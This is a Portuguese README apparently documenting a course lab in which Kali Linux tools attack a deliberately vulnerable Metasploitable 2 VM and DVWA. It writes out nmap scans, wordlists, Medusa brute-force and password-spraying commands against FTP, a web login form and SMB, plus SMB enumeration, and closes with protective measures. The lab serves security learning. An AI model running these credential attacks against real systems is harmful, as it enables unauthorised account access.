# Laboratório de Ataques de Força Bruta com Kali Linux e Medusa

## Sobre o projeto

Este repositório documenta as atividades práticas realizadas durante o desafio de cibersegurança da DIO, utilizando Kali Linux, Medusa e máquinas virtuais vulneráveis para estudar técnicas de autenticação, criação de wordlists, enumeração de serviços e testes controlados de segurança.

O laboratório foi desenvolvido em ambiente virtual, com o objetivo de compreender como funcionam ataques de força bruta e como credenciais fracas podem comprometer serviços.

## Objetivos

- Conhecer e utilizar o Nmap para identificar serviços disponíveis.
- Criar listas de usuários e senhas (*wordlists*).
- Utilizar o Medusa para testar autenticações.
- Realizar testes de autenticação FTP.
- Conhecer a aplicação DVWA.
- Realizar enumeração de informações por meio do serviço SMB.
- Compreender técnicas de força bruta e Password Spraying.
- Verificar compartilhamentos SMB com o Smbclient.
- Identificar riscos relacionados a configurações inadequadas de segurança.

## Ambiente utilizado

| Componente | Descrição |
|---|---|
| Sistema operacional | Kali Linux |
| Máquina vulnerável | Metasploitable 2 |
| Ferramenta de reconhecimento | Nmap |
| Ferramenta de enumeração | Enum4linux |
| Ferramenta de testes de autenticação | Medusa |
| Cliente SMB | Smbclient |
| Aplicação web vulnerável | DVWA |
| Virtualização | Oracle VirtualBox |
| IP da máquina vulnerável | `192.168.56.101` |

---

## 1. Alcançando a máquina vulnerável no Metasploitable 2

Nesta etapa, foi realizado o reconhecimento inicial da máquina vulnerável utilizando o Nmap e, em seguida, foi iniciada uma conexão com o serviço FTP.

### 1.1. Identificação de serviços com Nmap

Comando utilizado:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

**Parâmetros utilizados:**

- `-sV`: identifica as versões dos serviços encontrados.
- `-p`: especifica as portas que serão verificadas.
- `192.168.56.101`: endereço IP da máquina vulnerável.

Portas verificadas:

| Porta | Serviço |
|---|---|
| 21 | FTP |
| 22 | SSH |
| 80 | HTTP |
| 139 | NetBIOS/SMB |
| 445 | SMB |

### 1.2. Conexão com o serviço FTP

Comando utilizado:

```bash
ftp 192.168.56.101
```

O comando inicia uma conexão com o serviço FTP disponibilizado pela máquina Metasploitable 2.

---

## 2. Criando arquivos de usuários e senhas comuns

Nesta etapa, foram criados dois arquivos de texto contendo nomes de usuários e senhas comuns. Esses arquivos foram utilizados como listas de referência para os testes de autenticação com o Medusa.

### 2.1. Criando a lista de usuários

Comando utilizado:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

Conteúdo do arquivo `users.txt`:

```text
user
msfadmin
admin
root
```

### 2.2. Criando a lista de senhas

Comando utilizado:

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Conteúdo do arquivo `pass.txt`:

```text
123456
password
qwerty
msfadmin
```

### 2.3. Teste de autenticação FTP com Medusa

Comando utilizado:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Explicação dos parâmetros:**

| Parâmetro | Função |
|---|---|
| `-h` | Define o endereço IP do alvo. |
| `-U` | Informa o arquivo contendo os nomes de usuários. |
| `-P` | Informa o arquivo contendo as senhas. |
| `-M ftp` | Seleciona o módulo FTP. |
| `-t 6` | Define a quantidade de threads utilizadas. |

O Medusa foi utilizado para testar combinações de usuários e senhas contra o serviço FTP da máquina vulnerável.

### 2.4. Validação do acesso FTP

Após o teste com o Medusa, foi realizada uma conexão manual para validar o acesso.

Comando:

```bash
ftp 192.168.56.101
```

Credencial identificada:

```text
Usuário: msfadmin
```

Trecho do resultado apresentado no terminal:

```text
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:beto): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

**Resultado:** a mensagem `230 Login successful` confirmou que a autenticação FTP foi realizada com sucesso.

---

## 3. Criação de Wordlists

Nesta aula, foi apresentada novamente a criação de wordlists, arquivos de texto que armazenam listas de nomes de usuários e senhas utilizadas em testes de autenticação.

### 3.1. Criando a lista de usuários

Comando utilizado:

```bash
echo -e "users\nmsfadmin\nadmin\nroot" > users.txt
```

Conteúdo do arquivo `users.txt`:

```text
users
msfadmin
admin
root
```

### 3.2. Criando a lista de senhas

Comando utilizado:

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Conteúdo do arquivo `pass.txt`:

```text
123456
password
qwerty
msfadmin
```

### 3.3. Entendendo os comandos

- `echo -e`: exibe o texto interpretando sequências de escape, como `\n`.
- `\n`: representa uma quebra de linha.
- `>`: redireciona o conteúdo para um arquivo, criando-o caso não exista ou sobrescrevendo seu conteúdo caso já exista.
- `users.txt`: arquivo que armazena os nomes de usuários.
- `pass.txt`: arquivo que armazena as senhas.

**Observação:** nesta aula, o primeiro item da lista de usuários foi escrito como `users`, diferentemente da etapa anterior, em que foi utilizado `user`. Como os comandos usam `>`, o conteúdo anterior dos arquivos é substituído pelo novo conteúdo.

---

## 4. Introdução ao DVWA – Damn Vulnerable Web Application

Nesta etapa, foi apresentada a aplicação DVWA, uma aplicação web intencionalmente vulnerável, desenvolvida para fins educacionais e para a prática de testes de segurança.

### 4.1. Acessando o DVWA

O acesso foi realizado pelo navegador Firefox no Kali Linux, utilizando o seguinte endereço:

```text
http://192.168.56.101/dvwa/login.php
```

A aula apresentou a interface de login e explicou o propósito do DVWA no aprendizado de segurança de aplicações web.

**Observação:** nesta etapa foi realizada apenas a apresentação da aplicação. O teste automatizado de força bruta no formulário de login ainda não havia sido documentado como executado.

---

## 5. Utilizando o Medusa para simular combinações de acesso

Nesta aula, foi apresentado o uso do Medusa para simular tentativas de autenticação no formulário de login web do DVWA, utilizando as wordlists de usuários e senhas criadas anteriormente.

### 5.1. Comando utilizado

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

### 5.2. Explicação dos parâmetros

| Parâmetro | Função |
|---|---|
| `-h 192.168.56.101` | Define o endereço IP da máquina alvo. |
| `-U users.txt` | Informa a lista de usuários. |
| `-P pass.txt` | Informa a lista de senhas. |
| `-M http` | Seleciona o módulo HTTP. |
| `-m PAGE:` | Informa o caminho da página de login. |
| `-m FORM:` | Define os campos enviados pelo formulário. |
| `-m 'FAIL=...'` | Define a mensagem que identifica uma tentativa de login malsucedida. |
| `-t 6` | Define a quantidade de threads utilizadas. |

### 5.3. Entendendo os campos do formulário

O formulário de login do DVWA utiliza os seguintes campos:

| Campo | Função |
|---|---|
| `username` | Campo destinado ao nome do usuário. |
| `password` | Campo destinado à senha. |
| `Login` | Campo associado ao envio do formulário. |

Os marcadores `^USER^` e `^PASS^` representam os valores de usuário e senha que serão substituídos pelas entradas das wordlists durante os testes.

### 5.4. Resultado do teste

O resultado da execução do comando ainda não foi documentado.

---

## 6. Ataque em cadeia: enumeração SMB e Password Spraying

Nesta etapa, foi apresentada a simulação de um cenário corporativo mal configurado, utilizando a enumeração SMB para coletar informações da máquina vulnerável.

A enumeração é uma etapa importante do reconhecimento, pois pode revelar informações sobre usuários, grupos e compartilhamentos disponíveis no serviço SMB.

### 6.1. Enumeração SMB com Enum4linux

Comando utilizado:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

**Explicação dos parâmetros:**

| Parâmetro | Função |
|---|---|
| `enum4linux` | Ferramenta utilizada para enumerar informações de servidores SMB. |
| `-a` | Executa um conjunto amplo de verificações de enumeração. |
| `192.168.56.101` | Endereço IP da máquina vulnerável. |
| `\|` | Encaminha a saída do comando para outro programa. |
| `tee enum4_output.txt` | Exibe o resultado no terminal e salva uma cópia no arquivo. |

### 6.2. Consultando o resultado da enumeração

Comando utilizado:

```bash
less enum4_output.txt
```

O comando `less` permite visualizar o conteúdo do arquivo gerado pela enumeração, facilitando a análise das informações coletadas.

### 6.3. Resultado da enumeração

A análise das informações retornadas pelo Enum4linux não foi documentada nesta versão.

### 6.4. Criação de lista de usuários para SMB

Nesta etapa, foi criada uma lista específica de usuários para os testes de autenticação SMB.

Comando utilizado:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

Conteúdo do arquivo `smb_users.txt`:

```text
user
msfadmin
service
```

### 6.5. Criação de lista de senhas para Password Spraying

Comando utilizado:

```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Conteúdo do arquivo `senhas_spray.txt`:

```text
password
123456
Welcome123
msfadmin
```

### 6.6. Teste de autenticação SMB com Medusa

Comando utilizado:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Explicação dos parâmetros:**

| Parâmetro | Função |
|---|---|
| `-h` | Define o endereço IP da máquina alvo. |
| `-U smb_users.txt` | Informa o arquivo com os nomes de usuários. |
| `-P senhas_spray.txt` | Informa o arquivo com as senhas utilizadas no teste. |
| `-M smbnt` | Seleciona o módulo SMB/NTLM. |
| `-t 2` | Define duas tarefas/threads simultâneas por host. |
| `-T 50` | Define o limite de tarefas/threads simultâneas para o conjunto de hosts. |

O comando foi utilizado para simular tentativas de autenticação no serviço SMB da máquina vulnerável, utilizando as listas de usuários e senhas criadas nesta etapa.

### 6.7. Resultado do Password Spraying

O resultado da execução do Medusa ainda não foi documentado.

---

## 7. Testando o acesso utilizando Smbclient

Nesta aula, foi utilizado o Smbclient para consultar os compartilhamentos disponibilizados pelo serviço SMB da máquina Metasploitable 2.

### 7.1. Comando utilizado

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

**Explicação dos parâmetros:**

| Parâmetro | Função |
|---|---|
| `smbclient` | Cliente de linha de comando utilizado para acessar serviços SMB. |
| `-L` | Solicita a listagem dos compartilhamentos disponibilizados pelo servidor. |
| `//192.168.56.101` | Endereço da máquina que disponibiliza o serviço SMB. |
| `-U msfadmin` | Informa o usuário utilizado na autenticação. |

O comando foi utilizado para verificar os compartilhamentos SMB disponibilizados pela máquina vulnerável, utilizando o usuário `msfadmin`.

### 7.2. Resultado do teste

A saída do comando ainda não foi documentada. Portanto, não foram especificados os compartilhamentos encontrados nem o resultado da autenticação.

---

## 8. Conceitos estudados

### 8.1. Brute Force (Força Bruta)

Técnica que consiste em testar diferentes combinações de credenciais até encontrar uma combinação válida.

### 8.2. Wordlists

Arquivos de texto que armazenam listas de usuários, senhas ou outras informações utilizadas em testes de segurança.

### 8.3. Medusa

Ferramenta utilizada para realizar testes de autenticação em diferentes serviços de rede, por meio de módulos específicos.

### 8.4. Password Spraying

Técnica que consiste em testar uma ou poucas senhas comuns contra vários usuários, em vez de testar muitas senhas para uma única conta.

### 8.5. Enumeração SMB

Processo de coleta de informações disponibilizadas por serviços SMB, como usuários, grupos e compartilhamentos, dependendo das permissões e configurações do servidor.

### 8.6. Smbclient

Ferramenta de linha de comando que permite interagir com serviços SMB, incluindo a consulta de compartilhamentos disponibilizados por um servidor.

---

## 9. Medidas de proteção

Algumas medidas que ajudam a reduzir os riscos de ataques de força bruta:

- Utilizar senhas fortes e exclusivas.
- Evitar senhas comuns ou previsíveis.
- Implementar bloqueio temporário após várias tentativas de autenticação.
- Utilizar autenticação multifator (MFA).
- Monitorar tentativas de login suspeitas.
- Limitar tentativas de autenticação por endereço IP ou conta.
- Restringir o acesso aos compartilhamentos SMB.
- Desabilitar acessos anônimos ou desnecessários.
- Manter os serviços e sistemas atualizados.

---

## 10. Conclusão

As atividades permitiram conhecer ferramentas utilizadas em testes de segurança, realizar o reconhecimento de serviços disponíveis em uma máquina vulnerável, criar wordlists e utilizar o Medusa para testar a autenticação FTP.

Também foi apresentada a aplicação DVWA e iniciado o estudo de testes de autenticação em formulários web.

Na etapa de enumeração SMB, foi utilizado o Enum4linux para coletar informações da máquina vulnerável. Em seguida, foram criadas listas específicas de usuários e senhas para simular tentativas de autenticação SMB com o Medusa.

Por fim, foi utilizado o Smbclient para consultar os compartilhamentos SMB disponibilizados pela máquina vulnerável.

O laboratório demonstra a importância de utilizar credenciais seguras e implementar mecanismos de proteção contra tentativas indevidas de autenticação.






